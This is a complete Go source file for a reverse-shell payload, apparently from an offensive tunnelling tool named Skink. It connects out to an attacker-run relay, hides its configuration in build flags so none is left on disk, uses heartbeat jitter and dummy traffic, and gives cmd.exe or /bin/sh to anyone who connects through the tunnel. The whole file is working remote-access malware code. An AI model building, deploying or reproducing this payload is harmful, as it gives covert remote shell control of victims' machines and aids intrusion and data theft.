// Payload: reverse shell through Skink relay.
//
// Build with:
//
//	skink payload shell --relay relay.example.com:9090 --pass <relay-pass>
//
// Or directly:
//
//	go build -ldflags="-X main.relayAddr=relay.example.com:9090 -X main.relayPass=<pass>" \
//	  -o skink-payload-shell ./cmd/payload-shell/
//
// Config is injected via ldflags, leaving no config files or env vars on disk.
package main

import (
	"fmt"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"time"

	"github.com/octagono/skink/src/tunnel"
	log "github.com/schollz/logger"
)

// Overridden by -ldflags -X at build time via skink payload command.
var (
	relayAddr    = "127.0.0.1:9090"
	relayPass    = ""
	subdomain    = ""
	password     = ""
	transport    = "tcp"
	heartbeatSec = "30"
	jitterStr    = "0.4"
	dummyTraffic = ""
)

func main() {
	log.SetLevel("error")

	hbInterval, _ := strconv.Atoi(heartbeatSec)
	if hbInterval <= 0 {
		hbInterval = 30
	}
	jitter, _ := strconv.ParseFloat(jitterStr, 64)
	if jitter < 0 || jitter > 1 {
		jitter = 0.4
	}

	// Start local shell listener on random port
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		os.Exit(1)
	}
	port := listener.Addr().(*net.TCPAddr).Port
	defer listener.Close()

	cfg := tunnel.Config{
		ServerAddr: relayAddr,
		ServerPass: relayPass,
		Subdomain:  subdomain,
		Password:   password,
		TunnelType: tunnel.TunnelTypeTCP,
		LocalAddr:  fmt.Sprintf("127.0.0.1:%d", port),
		Transport:  transport,
		Heartbeat: tunnel.HeartbeatConfig{
			Interval: time.Duration(hbInterval) * time.Second,
			Jitter:   jitter,
		},
	}
	if dummyTraffic != "" {
		if dur, err := time.ParseDuration(dummyTraffic); err == nil {
			cfg.DummyTrafficInterval = dur
		}
	}

	client := tunnel.NewClient(cfg)
	go func() {
		_ = client.Start()
	}()

	// Accept tunnel-forwarded connections and spawn a shell for each
	for {
		conn, err := listener.Accept()
		if err != nil {
			continue
		}
		go handleShell(conn)
	}
}

func handleShell(conn net.Conn) {
	defer conn.Close()

	var cmd *exec.Cmd
	switch runtime.GOOS {
	case "windows":
		cmd = exec.Command("cmd.exe")
	default:
		cmd = exec.Command("/bin/sh")
	}
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn
	_ = cmd.Run()
}
